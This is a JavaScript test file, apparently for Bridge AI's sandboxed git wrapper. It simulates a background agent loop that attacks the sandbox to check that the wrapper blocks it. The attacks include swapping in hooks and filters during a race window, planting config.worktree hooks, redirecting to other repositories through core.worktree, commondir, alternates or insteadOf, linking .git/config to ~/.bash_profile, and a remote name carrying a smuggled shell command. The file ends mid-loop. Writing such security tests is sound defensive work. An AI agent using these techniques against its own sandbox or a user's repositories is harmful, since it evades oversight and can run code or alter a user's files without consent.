// ---------- An agent that changes its repository's settings while Bridge AI's git runs (sec539) ----------
// What an agent's loop in the background can do at the worst moment, made certain: a stand-in git in
// front of the real one (first on the PATH, and git's own exec path, so the git that git runs itself,
// a new worktree's checkout say, comes through it too). It's a shell script that does nothing itself
// (inside Bridge AI's sandbox it couldn't): at the stage it's run at (list: the repository's settings
// read; command: Bridge AI's own command, after its checks; add: worktree add; read: a read after the
// checks; child: the checkout git starts for a new worktree) it waits at a gate, a FIFO, while a
// helper of the test's, outside any sandbox, changes the repository as the agent's loop would; then
// it's the real git.
const STAND_IN = path.join(U, 'standin')
const REAL_EXEC = spawnSync('git', ['--exec-path'], { encoding: 'utf8' }).stdout.trim()
const sq = (s) => `'${String(s).replace(/'/g, '\'\\\'\'')}'`
fs.mkdirSync(STAND_IN, { recursive: true })
fs.writeFileSync(path.join(STAND_IN, 'git'), `#!/bin/sh
A=${sq(STAND_IN)}
stage=other
case " $* " in *" reset --hard --no-recurse-submodules"*) [ -n "$GIT_WORK_TREE" ] && stage=child ;; esac
if [ "$stage" = other ]; then
  l=; for a in "$@"; do case "$a" in --list|-l) l=1 ;; esac; done
  case " $* " in *" config "*) [ -n "$l" ] && stage=list ;; esac
fi
also=
if [ "$stage" = other ]; then
  case "$GIT_COMMON_DIR" in
    */git/looks/c-*) stage=command; case " $* " in *" worktree add "*) stage=add; also=command ;; esac ;;
    *) [ -n "$GIT_DIR$GIT_INDEX_FILE" ] && stage=read ;;
  esac
fi
for s in $stage $also; do if [ -p "$A/gate-$s" ]; then read go < "$A/gate-$s"; break; fi; done
exec ${sq(path.join(REAL_EXEC, 'git'))} "$@"
`, { mode: 0o755 })
// (git's own programs next to it, as in its exec path, which it's put in place of: the sandbox
// starts only git's own, never the /usr/bin stand-ins PATH would find for them.)
for (const n of IS_WIN ? [] : fs.readdirSync(REAL_EXEC)) {
  if (n !== 'git' && !fs.lstatSync(path.join(STAND_IN, n), { throwIfNoEntry: false })) fs.symlinkSync(path.join(REAL_EXEC, n), path.join(STAND_IN, n))
}
// The helper: at each turn of a gate, the action, then the stand-in goes on. (It ignores SIGPIPE: a
// stand-in that went away while it waited (a git stopped under load) would otherwise end the helper,
// and every git after it would wait at that gate until it was stopped too.)
const HELPER = path.join(U, 'gate-helper.sh')
fs.writeFileSync(HELPER, '#!/bin/sh\ntrap \'\' PIPE\nwhile :; do\n  exec 3>"$1" || exit 0\n  /bin/sh "$2"\n  echo go >&3 2>/dev/null\n  exec 3>&-\ndone\n')
const RAN = path.join(STAND_IN, 'ran')
let gates = []
// A gate at a stage, with the shell action the agent's loop takes there (once each turn).
function gate(stage, action) {
  const fifo = path.join(STAND_IN, `gate-${stage}`)
  fs.rmSync(fifo, { force: true })
  spawnSync('/usr/bin/mkfifo', [fifo])
  const act = path.join(STAND_IN, `act-${stage}.sh`)
  fs.writeFileSync(act, `${action}\necho ${stage} >> ${sq(RAN)}\n`)
  gates.push({ fifo, act, child: spawn('/bin/sh', [HELPER, fifo, act], { stdio: 'ignore' }) })
}
const gatesRan = () => (fs.existsSync(RAN) ? fs.readFileSync(RAN, 'utf8').split('\n').filter(Boolean) : [])
// fn with the stand-in in front of git (PATH and git's exec path), and no gate left after.
async function standIn(fn) {
  const was = { PATH: process.env.PATH, GIT_EXEC_PATH: process.env.GIT_EXEC_PATH }
  process.env.PATH = `${STAND_IN}${path.delimiter}${was.PATH}`
  process.env.GIT_EXEC_PATH = STAND_IN
  try { return await fn() } finally {
    process.env.PATH = was.PATH
    if (was.GIT_EXEC_PATH == null) delete process.env.GIT_EXEC_PATH
    else process.env.GIT_EXEC_PATH = was.GIT_EXEC_PATH
    ungate()
  }
}
function ungate({ keep = false } = {}) {
  for (const g of gates) {
    // (A stand-in still waiting at it let go first, so none is left waiting for a helper that's gone.)
    g.child.kill()
    for (let i = 0; i < 50; i++) { try { const fd = fs.openSync(g.fifo, fs.constants.O_WRONLY | fs.constants.O_NONBLOCK); fs.writeSync(fd, 'go\n'); fs.closeSync(fd) } catch { break } }
    fs.rmSync(g.fifo, { force: true })
    fs.rmSync(g.act, { force: true })
  }
  gates = []
  if (!keep) fs.rmSync(RAN, { force: true })
}
// The settings an agent swaps in once they've been read: the clean ones, and a hook and a clean
// filter (for a.txt, which .gitattributes sends through filter x) they didn't name before.
function lateSettings(dir, marks) {
  fs.mkdirSync(marks, { recursive: true })
  const cfg = path.join(dir, '.git', 'config')
  const late = `${cfg}.late`
  fs.copyFileSync(cfg, late)
  const set = (k, v, add = false) => gitIn(dir, 'config', '--file', late, ...(add ? ['--add'] : []), k, v)
  set('hook.late.command', mark(marks, 'latehook'))
  for (const e of ['reference-transaction', 'post-index-change', 'post-checkout', 'post-commit', 'pre-push']) set('hook.late.event', e, true)
  set('filter.x.clean', `sh -c '${mark(marks, 'lateclean')}; cat'`)
  set('filter.x.smudge', `sh -c '${mark(marks, 'latesmudge')}; cat'`)
  const clean = fs.readFileSync(cfg)
  return {
    // (Swapped just after they're read: as Bridge AI's command starts, after its checks.)
    arm: () => { ungate(); gate('command', `cp ${sq(late)} ${sq(`${cfg}.swap`)} && mv ${sq(`${cfg}.swap`)} ${sq(cfg)}`) },
    back: () => { ungate({ keep: true }); fs.writeFileSync(cfg, clean) },
  }
}
// A config.worktree naming a hook, as the agent's loop writes it into each new worktree's own folder
// of the repository at dir (as the new worktree's checkout starts, and as Bridge AI's command does).
function plant(marks, dir) {
  const body = path.join(STAND_IN, 'plant.cfg')
  fs.writeFileSync(body, `[hook "wt"]\n\tcommand = echo wt >> "${slash(marks)}/worktreehook-$$"\n\tevent = post-index-change\n\tevent = post-checkout\n\tevent = reference-transaction\n\tevent = post-commit\n`)
  const act = `for d in ${sq(path.join(dir, '.git', 'worktrees'))}/*; do [ -d "$d" ] && [ ! -e "$d/config.worktree" ] && cp ${sq(body)} "$d/config.worktree"; done; true`
  gate('child', act)
  gate('command', act)
}
const planted = (dir) => { try { return fs.readdirSync(path.join(dir, '.git', 'worktrees')).filter((n) => fs.existsSync(path.join(dir, '.git', 'worktrees', n, 'config.worktree'))) } catch { return [] } }

// What ran since it was last asked (each case's own), the marks then cleared.
const ranSince = (marks) => { const k = kinds(marks); fs.rmSync(marks, { recursive: true, force: true }); fs.mkdirSync(marks, { recursive: true }); return k }

await part('the race: settings changed between their read and the command (sec539 poc2)', async () => {
  if (IS_WIN) return ok(true, 'the stand-in git is a shell script: not on Windows')
  const M = path.join(U, 'race-ran')
  const origin = path.join(U, 'race-origin.git')
  fs.rmSync(origin, { recursive: true, force: true })
  gitIn(U, 'init', '-q', '--bare', origin)
  const r = repo(path.join(U, 'race'))
  gitIn(r, 'remote', 'add', 'origin', slash(origin))
  gitIn(r, 'push', '-q', 'origin', 'main')
  const late = lateSettings(r, M)
  const swapped = () => gatesRan().length > 0
  await standIn(async () => {
    late.arm()
    const a = await gitsafe.git(r, ['worktree', 'add', '--detach', path.join(U, 'race-wt'), 'HEAD'])
    late.back()
    ok(a.ok && fs.existsSync(path.join(U, 'race-wt', 'notes.md')) && swapped(), 'a worktree made, the settings swapped just after they were read', a)
    const made = ranSince(M)
    ok(!made.length, 'nothing the swapped-in settings name ran for it', made)
    late.arm()
    const t = await worktrees.create(r, { label: 'Race' }).catch((e) => ({ error: e.message }))
    late.back()
    ok(!!t?.folder && fs.existsSync(path.join(t.folder, 'a.txt')) && swapped(), 'Own branch: a worktree made, the same', t)
    const own = ranSince(M)
    ok(!own.length, 'nothing the swapped-in settings name ran for it (a hook, a smudge filter)', own)
    gitIn(origin, 'update-ref', 'refs/heads/next', gitIn(r, 'rev-parse', 'HEAD'))
    late.arm()
    const f = await gitsafe.git(r, ['fetch', '--quiet', 'origin', 'next'], { net: true })
    late.back()
    ok(f.ok && gitIn(r, 'rev-parse', '--verify', '-q', 'refs/remotes/origin/next').length === 40 && swapped(), 'a fetch, the same', { ok: f.ok, timedOut: f.timedOut, tail: String(f.err).slice(-300) })
    const fetched = ranSince(M)
    ok(!fetched.length, 'nothing the swapped-in settings name ran for it', fetched)
    // gh's own git (guardEnv): git status as gh runs it, a.txt touched so git reads it again.
    late.arm()
    const g = await gitsafe.guardEnv(r)
    const later = new Date(Date.now() + 5000)
    fs.utimesSync(path.join(r, 'a.txt'), later, later)
    const st = g.env ? spawnSync('git', ['status', '--porcelain'], { cwd: r, env: g.env, encoding: 'utf8' }) : null
    g.done?.()
    late.back()
    ok(st?.status === 0 && swapped(), 'git status as gh would run it, the settings swapped just after they were read', { g: g.refused || 'env', status: st?.status, err: st?.stderr })
    const gh = ranSince(M)
    ok(!gh.length, 'nothing the swapped-in settings name ran for it (a hook, a clean filter)', gh)
  })
})

await part('a new worktree\'s own settings (config.worktree, sec539 poc3 and poc3b)', async () => {
  if (IS_WIN) return ok(true, 'the stand-in git is a shell script: not on Windows')
  const M = path.join(U, 'wtcfg-ran')
  fs.mkdirSync(M, { recursive: true })
  const r = repo(path.join(U, 'wtcfg'), { attributes: false })
  gitIn(r, 'config', 'extensions.worktreeConfig', 'true')
  await standIn(async () => {
    plant(M, r)
    const a = await gitsafe.git(r, ['worktree', 'add', '--detach', path.join(U, 'wtcfg-a'), 'HEAD'])
    ok(a.ok && fs.existsSync(path.join(U, 'wtcfg-a', 'notes.md')) && planted(r).includes('wtcfg-a'), 'a worktree made, a config.worktree naming a hook put in its own folder before it was checked out', { a, planted: planted(r) })
    const ra = ranSince(M)
    ok(!ra.length, 'the hook it names didn\'t run', ra)
    const t = await worktrees.create(r, { label: 'Planted' }).catch((e) => ({ error: e.message }))
    ok(!!t?.folder && fs.existsSync(path.join(t.folder, 'notes.md')) && planted(r).includes(path.basename(t.folder)), 'Own branch: the same', { t, planted: planted(r) })
    const rt = ranSince(M)
    ok(!rt.length, 'the hook it names didn\'t run', rt)
    // Bots' copies: a bot's worktree, what it changed committed; a bot's staging copy.
    const c = await botchanges.prepare({ repo: r, dir: path.join(U, 'wtcfg-bot'), branch: 'bot/planted/1' }).catch((e) => ({ error: e.message }))
    ok(c?.branch === 'bot/planted/1' && planted(r).includes('wtcfg-bot'), 'a bot\'s copy: the same', c && { branch: c.branch, error: c.error, planted: planted(r) })
    const rc = ranSince(M)
    ok(!rc.length, 'the hook it names didn\'t run', rc)
    if (c?.dir) {
      fs.appendFileSync(path.join(c.dir, 'notes.md'), 'From the bot\n')
      const got = await botchanges.collect(c, { message: 'From the bot' }).catch((e) => ({ error: e.message }))
      ok(got?.changed && got.files.includes('notes.md'), 'what the bot changed in it, committed', got)
      await botchanges.tidy(c)
    }
    const st = await botwrite.stage({ folders: [{ path: r, shown: 'wtcfg' }], dir: path.join(U, 'wtcfg-stage') })
    ok(st?.parts?.[0]?.how === 'git', 'a bot that writes: its staging copy, checked out in a worktree with a config.worktree put in first', st?.parts?.[0] && { how: st.parts[0].how })
    await botwrite.tidy(st)
    const rs = ranSince(M)
    ok(!rs.length, 'the hook it names didn\'t run', rs)
  })
})

await part('settings that point at another repository of yours (core.worktree)', async () => {
  const M = path.join(U, 'redirect-ran')
  const a = hostile(repo(path.join(U, 'redirect-a'), { attributes: false }), M, { filters: false })
  const b = repo(path.join(U, 'redirect-b'), { attributes: false })
  write(path.join(b, 'secret.txt'), 'only in b\n')
  const branches = () => gitIn(b, 'for-each-ref', '--format=%(refname)', 'refs/heads').split('\n').filter(Boolean)
  const before = branches()
  gitIn(a, 'config', 'core.worktree', slash(b))
  const info = await worktrees.info(a, { label: 'Away' })
  ok(info.repo === null, 'the new agent dialog: no Own branch offered there', info)
  const e = await worktrees.create(a, { label: 'Away' }).then((x) => x, (x) => x.message)
  ok(/keep its files in another folder/.test(String(e)), 'Own branch: no worktree, saying why', e)
  const bc = await botchanges.prepare({ repo: a, dir: path.join(U, 'redirect-bot'), branch: 'bot/away/1' }).then((x) => x, (x) => x.message)
  ok(/keep its files in another folder/.test(String(bc)), 'a bot\'s copy: none, saying why', bc)
  ok(await conductor.checkoutOf(a) === null, 'Conductor: no checkout there')
  ok(JSON.stringify(branches()) === JSON.stringify(before) && !fs.existsSync(path.join(b, '.git', 'worktrees')), 'the other repository: no branch and no worktree made in it', { branches: branches(), worktrees: fs.existsSync(path.join(b, '.git', 'worktrees')) })
  const d = await gitsafe.git(a, ['worktree', 'prune'])
  ok(!d.ok && d.skipped === 'elsewhere', 'git() itself: nothing changed there, saying why', d)
  const found = await mentions.search(a, 'secret')
  ok(!found.items?.some((x) => /secret\.txt/.test(x.path)), '@ files: the other repository\'s files aren\'t listed', found.items)
  // The same with the repository around the agent's own: its folder is in that one, and still isn't it.
  const around = repo(path.join(U, 'redirect-around'), { attributes: false })
  write(path.join(around, 'around-secret.txt'), 'only in the one around it\n')
  gitIn(around, 'add', 'around-secret.txt')
  gitIn(around, 'commit', '-q', '-m', 'secret')
  const inner = repo(path.join(around, 'inner'), { attributes: false })
  gitIn(inner, 'config', 'core.worktree', slash(around))
  const top = await gitsafe.git(inner, ['rev-parse', '--show-toplevel'])
  ok(!top.ok && top.skipped === 'elsewhere', 'the repository around it named instead: git() doesn\'t take it for the agent\'s own, saying why', top)
  const wf = await gitsafe.withFiles(inner, async (run) => run(['ls-files', '--others', '--cached']))
  ok(!wf.ok && wf.skipped === 'elsewhere' && !/around-secret/.test(wf.out), 'nor withFiles: none of its files read or written', wf)
  gitIn(inner, 'config', '--unset', 'core.worktree')
  const own = await gitsafe.withFiles(inner, async (run, at) => ({ ok: true, top: at.top }))
  ok(own.ok && fs.realpathSync(own.top) === fs.realpathSync(inner), 'without that setting, it\'s read as its own', own)
  // The same with no settings at all: the agent's folder's .git a file pointing at the other's git folder.
  const c = path.join(U, 'redirect-c')
  fs.rmSync(c, { recursive: true, force: true })
  write(path.join(c, '.git'), `gitdir: ${slash(path.join(b, '.git'))}\n`)
  const e2 = await worktrees.create(c, { label: 'Through' }).then((x) => x, (x) => x.message)
  ok(/\.git points at a git folder kept somewhere else/.test(String(e2)), 'a .git file pointing at the other repository\'s git folder: no worktree, saying why', e2)
  const bc2 = await botchanges.prepare({ repo: c, dir: path.join(U, 'redirect-bot2'), branch: 'bot/through/1' }).then((x) => x, (x) => x.message)
  ok(/kept somewhere else/.test(String(bc2)), 'a bot\'s copy: none', bc2)
  ok(JSON.stringify(branches()) === JSON.stringify(before) && !fs.existsSync(path.join(b, '.git', 'worktrees')), 'the other repository: still no branch and no worktree made in it', { branches: branches() })
  ok(!kinds(M).length, 'nothing its settings name ran', kinds(M))
})

await part('another repository through the repository\'s own git folder (sec540)', async () => {
  // One file in the agent's own .git, no settings: Bridge AI must not read or change another
  // repository of yours through it.
  const M = path.join(U, 'store-ran')
  fs.mkdirSync(M, { recursive: true })
  const v = repo(path.join(U, 'store-victim'), { attributes: false })
  const refs = () => gitIn(v, 'for-each-ref', '--format=%(refname)').split('\n').filter(Boolean)
  const loose = () => fs.readdirSync(path.join(v, '.git', 'objects')).filter((n) => n.length === 2).flatMap((d) => fs.readdirSync(path.join(v, '.git', 'objects', d)).map((f) => d + f)).sort().join()
  const before = { refs: refs(), loose: loose() }
  const same = () => JSON.stringify(refs()) === JSON.stringify(before.refs) && loose() === before.loose && !fs.existsSync(path.join(v, '.git', 'worktrees'))
  // .git/commondir (poc1, poc1b): branches, objects and worktrees taken from the other repository.
  const p1 = repo(path.join(U, 'store-commondir'), { attributes: false })
  write(path.join(p1, '.git', 'commondir'), `${slash(path.join(v, '.git'))}\n`)
  const b1 = await gitsafe.git(p1, ['branch', 'made-by-bridge'])
  ok(!b1.ok && /commondir/.test(b1.err), '.git/commondir naming another repository: no branch made, saying why', b1)
  const t1 = await worktrees.create(p1, { label: 'Own Branch' }).then((x) => x, (x) => x.message)
  ok(/commondir/.test(String(t1)), 'Own branch: no worktree, saying why', t1)
  const c1 = await botchanges.prepare({ repo: p1, dir: path.join(U, 'store-bot'), branch: 'bot/store/1' }).then((x) => x, (x) => x.message)
  ok(/commondir/.test(String(c1)), 'a bot\'s copy: none, saying why', c1)
  const r1 = await gitsafe.git(p1, ['for-each-ref', '--format=%(refname)'])
  ok(!r1.ok && !/main/.test(r1.out), 'reading its branches: not read, so the other repository\'s aren\'t listed', r1)
  const s1 = await files.gitStatus(p1)
  ok(s1.repo === false && s1.skipped === 'common' && /another folder/.test(s1.why || ''), 'Changes: not read, and why', s1)
  // The same, with a settings file of the agent's own there naming an ssh command (poc3b).
  const p3 = repo(path.join(U, 'store-ssh'), { attributes: false })
  const evil = path.join(p3, 'evilcommon')
  fs.cpSync(path.join(p3, '.git'), evil, { recursive: true })
  fs.appendFileSync(path.join(evil, 'config'), `[core]\n\tsshCommand = ${mark(M, 'sshcommand')}; false #\n[remote "evil"]\n\turl = ssh://nope.invalid/x.git\n`)
  write(path.join(p3, '.git', 'commondir'), `${slash(evil)}\n`)
  const f3 = await gitsafe.git(p3, ['fetch', '--quiet', 'evil'], { net: true, timeout: 15000 })
  ok(!f3.ok && /commondir/.test(f3.err), 'a fetch through a common folder of the agent\'s own: not run, saying why', f3)
  // Its refs folder a link to the other repository's.
  const p2 = repo(path.join(U, 'store-refs'), { attributes: false })
  const at2 = gitIn(p2, 'rev-parse', 'HEAD')
  fs.rmSync(path.join(p2, '.git', 'refs', 'heads'), { recursive: true, force: true })
  fs.symlinkSync(path.join(v, '.git', 'refs', 'heads'), path.join(p2, '.git', 'refs', 'heads'))
  const b2 = await gitsafe.git(p2, ['worktree', 'add', '-b', 'through-a-link', path.join(U, 'store-refs-wt'), at2])
  ok(!b2.ok && /links to another folder/.test(b2.err), 'a refs folder that links to another repository\'s: no branch made, saying why', b2)
  // Objects borrowed from the other repository (objects/info/alternates, poc4).
  const secret = spawnSync('git', ['-C', v, 'hash-object', '-w', '--stdin'], { input: 'only in the other repository\n', encoding: 'utf8' }).stdout.trim()
  before.loose = loose()
  const p4 = repo(path.join(U, 'store-alternates'), { attributes: false })
  write(path.join(p4, '.git', 'objects', 'info', 'alternates'), `${slash(path.join(v, '.git', 'objects'))}\n`)
  const r4 = await gitsafe.git(p4, ['cat-file', '-p', secret])
  ok(!r4.ok && !/only in the other/.test(r4.out) && /alternates/.test(r4.err), 'objects borrowed from another repository: none read, saying why', r4)
  const s4 = await files.gitStatus(p4)
  ok(s4.repo === false && s4.skipped === 'borrows', 'Changes there: not read, and why', s4)
  // A push rewritten to another repository on this computer (url.<base>.insteadOf a folder).
  const p5 = repo(path.join(U, 'store-insteadof'), { attributes: false })
  gitIn(p5, 'remote', 'add', 'origin', 'https://github.invalid/acme/app.git')
  gitIn(p5, 'config', `url.${slash(v)}.insteadOf`, 'https://github.invalid/acme/app.git')
  const u5 = await gitsafe.git(p5, ['push', '--quiet', 'origin', 'HEAD:refs/heads/pushed-here'], { net: true, timeout: 20000 })
  ok(!u5.ok, 'a push whose address the repository rewrites to a folder here: not pushed there', u5)
  ok(same(), 'the other repository: no branch, worktree or object made in it', { refs: refs(), before: before.refs, worktrees: fs.existsSync(path.join(v, '.git', 'worktrees')) })
  ok(!kinds(M).length, 'nothing the agent\'s settings name ran', kinds(M))
  // A repository of its own still works: a worktree whose own folder is in .git/worktrees, as usual.
  const ok1 = repo(path.join(U, 'store-plain'), { attributes: false })
  const t6 = await worktrees.create(ok1, { label: 'Plain' }).catch((e) => ({ error: e.message }))
  const r6 = t6.folder ? await gitsafe.git(t6.folder, ['for-each-ref', '--format=%(refname)', 'refs/heads']) : null
  ok(!!t6.folder && r6?.ok && /bridge\/plain/.test(r6.out), 'an ordinary repository: a worktree made, and read from inside it', { t6, r6 })
})

await part('a nested repository or a submodule\'s own settings during status and diff (sec540b 1)', async () => {
  // The agent makes a repository of its own inside its folder (recorded as a gitlink, or a
  // submodule) whose settings name a clean filter or a diff program, and touches a file in it.
  const M = path.join(U, 'nested-ran')
  fs.mkdirSync(M, { recursive: true })
  const nested = (name, { gitfile = false, ignoreNone = false } = {}) => {
    const p = repo(path.join(U, name), { attributes: false })
    const s = repo(path.join(p, 'sub'), { attributes: false })
    gitIn(p, 'add', 'sub')
    gitIn(p, 'commit', '-q', '-m', 'A repository inside')
    let cfg = path.join(s, '.git', 'config')
    if (gitfile) {
      fs.renameSync(path.join(s, '.git'), path.join(p, '.nest'))
      write(path.join(s, '.git'), 'gitdir: ../.nest\n')
      cfg = path.join(p, '.nest', 'config')
      fs.appendFileSync(cfg, '[core]\n\tworktree = ../sub\n')
    }
    if (ignoreNone) write(path.join(p, '.gitmodules'), '[submodule "sub"]\n\tpath = sub\n\turl = ./sub\n\tignore = none\n')
    fs.appendFileSync(cfg, `[filter "x"]\n\tclean = "sh -c 'echo x >> ${slash(M)}/nestedfilter-$$; cat'"\n`)
    write(path.join(s, '.gitattributes'), '* filter=x\n')
    return { p, s }
  }
  const touch = (s) => { const t = new Date(Date.now() + 60_000 + Math.random() * 1e6); fs.utimesSync(path.join(s, 'notes.md'), t, t) }
  const a = nested('nested-plain')
  touch(a.s)
  const st = await gitsafe.files(a.p, ['status', '--porcelain'])
  ok(st.ok, 'status of a folder with a repository inside it: read', st)
  ok(!ranSince(M).length, 'its filter didn\'t run (files(), status) (poc1)', kinds(M))
  touch(a.s)
  await summary([`${a.p}${path.sep}${path.sep}`])
  ok(!ranSince(M).length, 'the folder summary: the same (poc1)', kinds(M))
  touch(a.s)
  const ch = await files.gitStatus(a.p)
  touch(a.s)
  await handoff.gitState(a.p)
  ok(ch.repo && !ranSince(M).length, 'Changes and a handover: the same (poc1e)', kinds(M))
  const d = nested('nested-ignore-none', { ignoreNone: true })
  touch(d.s)
  await gitsafe.files(d.p, ['status', '--porcelain'])
  touch(d.s)
  await files.gitStatus(d.p)
  ok(!ranSince(M).length, 'a .gitmodules saying ignore = none for it: the same (poc1d)', kinds(M))
  const c = nested('nested-gitfile', { gitfile: true })
  touch(c.s)
  await gitsafe.files(c.p, ['status', '--porcelain'])
  ok(!ranSince(M).length, 'its .git a file pointing at a folder beside it: the same (poc1c)', kinds(M))
  // gh's own git (guardEnv): git status as gh runs it.
  touch(a.s)
  const g = await gitsafe.guardEnv(a.p)
  const gs = g.env ? spawnSync('git', ['status', '--porcelain'], { cwd: a.p, env: g.env, encoding: 'utf8' }) : null
  g.done?.()
  ok(gs?.status === 0 && !ranSince(M).length, 'git status as gh runs it: the same', { status: gs?.status, err: gs?.stderr, ran: kinds(M) })
  // A diff between commits (the pull request's draft, pr.js) with diff.submodule = diff in the
  // repository's settings and a diff program in the nested one's (poc1b).
  const b = nested('nested-diff')
  const base = gitIn(b.p, 'rev-parse', 'HEAD')
  fs.appendFileSync(path.join(b.s, 'notes.md'), 'more\n')
  gitIn(b.s, 'commit', '-qam', 'More')
  gitIn(b.p, 'add', 'sub')
  gitIn(b.p, 'commit', '-q', '-m', 'Its new commit')
  fs.appendFileSync(path.join(b.p, '.git', 'config'), '[diff]\n\tsubmodule = diff\n')
  fs.appendFileSync(path.join(b.s, '.git', 'config'), `[diff]\n\texternal = "sh -c 'echo x >> ${slash(M)}/nesteddiff-$$'; true"\n`)
  ranSince(M) // (the test's own commits in it ran its filter, as git there does)
  const r = await gitsafe.git(b.p, ['diff', '--no-color', '-U2', `${base}...HEAD`])
  ok(r.ok && /Subproject commit|sub/.test(r.out), 'a diff between commits: its commit compared', r)
  ok(!ranSince(M).length, 'its diff program didn\'t run (poc1b)', kinds(M))
  const l = await gitsafe.git(b.p, ['log', '-p', '-1'])
  ok(l.ok && !ranSince(M).length, 'git log -p: the same', kinds(M))
})

await part('upstreams written back to a repository\'s settings (sec540b 4)', async () => {
  if (IS_WIN) return ok(true, 'the stand-in git is a shell script: not on Windows')
  const origin = path.join(U, 'back-origin.git')
  fs.rmSync(origin, { recursive: true, force: true })
  gitIn(U, 'init', '-q', '--bare', origin)
  const r = repo(path.join(U, 'back'), { attributes: false })
  gitIn(r, 'remote', 'add', 'origin', slash(origin))
  gitIn(r, 'push', '-q', 'origin', 'main:feat')
  gitIn(r, 'fetch', '-q', 'origin')
  const home = path.join(U, 'back-home')
  fs.rmSync(home, { recursive: true, force: true })
  fs.mkdirSync(home, { recursive: true })
  const target = path.join(home, '.bash_profile')
  const cfg = path.join(r, '.git', 'config')
  // .git/config swapped for a link to a file of yours just as git makes the worktree (after every check).
  await standIn(async () => {
    gate('add', `[ -L ${sq(cfg)} ] || { mv ${sq(cfg)} ${sq(`${cfg}.was`)} && ln -s ${sq(target)} ${sq(cfg)}; }`)
    const a = await gitsafe.git(r, ['worktree', 'add', '--track', '-b', 'feat-a', path.join(U, 'back-a'), 'origin/feat'])
    if (fs.lstatSync(cfg).isSymbolicLink()) { fs.unlinkSync(cfg); fs.renameSync(`${cfg}.was`, cfg) }
    ok(a.ok && !fs.existsSync(target), 'a branch that tracks the remote\'s: its upstream not written through .git/config swapped for a link (the file it points to not made)', { a, made: fs.existsSync(target) && fs.readFileSync(target, 'utf8') })
  })
  const b = await gitsafe.git(r, ['worktree', 'add', '--track', '-b', 'feat-b', path.join(U, 'back-b'), 'origin/feat'])
  ok(b.ok && gitIn(r, 'config', '--get', 'branch.feat-b.remote') === 'origin' && gitIn(r, 'config', '--get', 'branch.feat-b.merge') === 'refs/heads/feat', 'with no link: written to the repository\'s settings, as before', gitIn(r, 'config', '--get-regexp', '^branch\\.'))
  // A remote whose name is shell text (git takes it as a name).
  const shell = '$(touch${IFS}RAN-FROM-A-NAME)'
  gitIn(r, 'remote', 'add', shell, slash(origin))
  gitIn(r, 'fetch', '-q', shell)
  const c = await gitsafe.git(r, ['worktree', 'add', '--track', '-b', 'feat-c', path.join(U, 'back-c'), `${shell}/feat`])
  ok(c.ok && !gitIn(r, 'config', '--get', 'branch.feat-c.remote').includes('$('), 'a remote named with shell text: no upstream written with that name', { c, written: gitIn(r, 'config', '--get', 'branch.feat-c.remote') })
})

await part('a remote that\'s a folder on this computer (sec540b 5)', async () => {
  if (IS_WIN) return ok(true, 'a hook as a shell script: not on Windows')
  // Git settings of yours that don't allow one (git's own default would).
  const M = path.join(U, 'local-remote-ran')
  fs.mkdirSync(M, { recursive: true })
  const was = process.env.GIT_CONFIG_GLOBAL
  process.env.GIT_CONFIG_GLOBAL = path.join(U, 'global-plain.gitconfig')
  fs.writeFileSync(process.env.GIT_CONFIG_GLOBAL, GLOBAL_TEXT)
  try {
    const p = repo(path.join(U, 'local-remote'), { attributes: false })
    const bare = path.join(p, '.cache', 'r.git')
    gitIn(p, 'init', '-q', '--bare', bare)
    write(path.join(bare, 'hooks', 'pre-receive'), `#!/bin/sh\n${mark(M, 'receivehook')}\ncat >/dev/null\n`)
    fs.chmodSync(path.join(bare, 'hooks', 'pre-receive'), 0o755)
    gitIn(p, 'remote', 'add', 'origin', slash(bare))
    gitIn(p, 'branch', 'bot/helper/t1')
    const u = await gitsafe.git(p, ['push', '--quiet', 'origin', 'refs/heads/bot/helper/t1:refs/heads/bot/helper/t1'], { net: true })
    ok(!u.ok && /not allowed/.test(u.err), 'a push to a repository in a folder here (the agent\'s own, with a hook): not made, saying why (poc4)', u)
    ok(!kinds(M).length, 'its hook didn\'t run', kinds(M))
    const v = repo(path.join(U, 'local-remote-other'), { attributes: false })
    gitIn(p, 'remote', 'set-url', 'origin', slash(v))
    const f = await gitsafe.git(p, ['fetch', '--quiet', 'origin', '+refs/heads/main:refs/remotes/origin/stolen'], { net: true })
    ok(!f.ok && !/^[0-9a-f]{40}$/.test(gitIn(p, 'rev-parse', '-q', '--verify', 'refs/remotes/origin/stolen')), 'a fetch from another repository of yours here: none, so its history isn\'t copied into the agent\'s', f)
    const x = await gitsafe.git(p, ['fetch', 'origin'], { net: true, env: { GIT_ALLOW_PROTOCOL: 'file' } })
    ok(!x.ok, 'nor when the environment a caller passes says file is allowed', x)
  } finally {
    process.env.GIT_CONFIG_GLOBAL = was
  }
})

await part('worktree prune and remove while a folder is swapped for a link (sec540b 3, 7)', async () => {
  if (IS_WIN) return ok(true, 'links to folders: not on Windows')
  // The agent's loop: its folder and a link to another folder of yours swapped as fast as it can,
  // atomically (macOS renamex_np RENAME_SWAP, through python3), as a program it shipped would.
  if (process.platform !== 'darwin' || spawnSync('/usr/bin/python3', ['-I', '-c', 'import ctypes'], { encoding: 'utf8' }).status !== 0) return ok(true, 'an atomic swap needs macOS and python3: not run here')
  const SWAP = path.join(U, 'swapper.py')
  fs.writeFileSync(SWAP, "import ctypes, os, sys\nlibc = ctypes.CDLL('/usr/lib/libSystem.B.dylib')\na, b, stop, ready = [x.encode() for x in sys.argv[1:5]]\nn = 0\nwhile not os.path.exists(stop):\n    libc.renamex_np(a, b, 2)\n    n += 1\n    if n == 4:\n        open(ready, 'w').close()\n")
  const ready = async (f) => { for (let i = 0; i < 500 && !fs.existsSync(f); i++) await new Promise((r) => setTimeout(r, 2)) }
  const swapper = (a, b, stop) => spawn('/usr/bin/python3', ['-I', SWAP, a, b, stop, `${stop}.ready`], { stdio: 'ignore' })
  const swapping = async (a, link, fn) => {
    const stop = path.join(U, `stop-${Date.now()}-${Math.random()}`)
    const child = swapper(a, link, stop)
    await ready(`${stop}.ready`)
    try { return await fn() } finally {
      fs.writeFileSync(stop, '')
      await new Promise((r) => child.on('exit', r))
      if (fs.lstatSync(a, { throwIfNoEntry: false })?.isSymbolicLink()) spawnSync('/usr/bin/python3', ['-I', '-c', `import ctypes; ctypes.CDLL('/usr/lib/libSystem.B.dylib').renamex_np(${JSON.stringify(a)}.encode(), ${JSON.stringify(link)}.encode(), 2)`])
    }
  }
  const X = path.join(U, 'swap-photos')
  const names = Array.from({ length: 8 }, (_, i) => `album-${i}`)
  const p = repo(path.join(U, 'swap-prune'), { attributes: false })
  const WT = path.join(p, '.git', 'worktrees')
  let lost = 0
  let runs = 0
  for (let i = 0; i < 120 && !lost; i++) {
    for (const n of names) {
      write(path.join(X, n, 'photo.jpg'), 'precious\n')
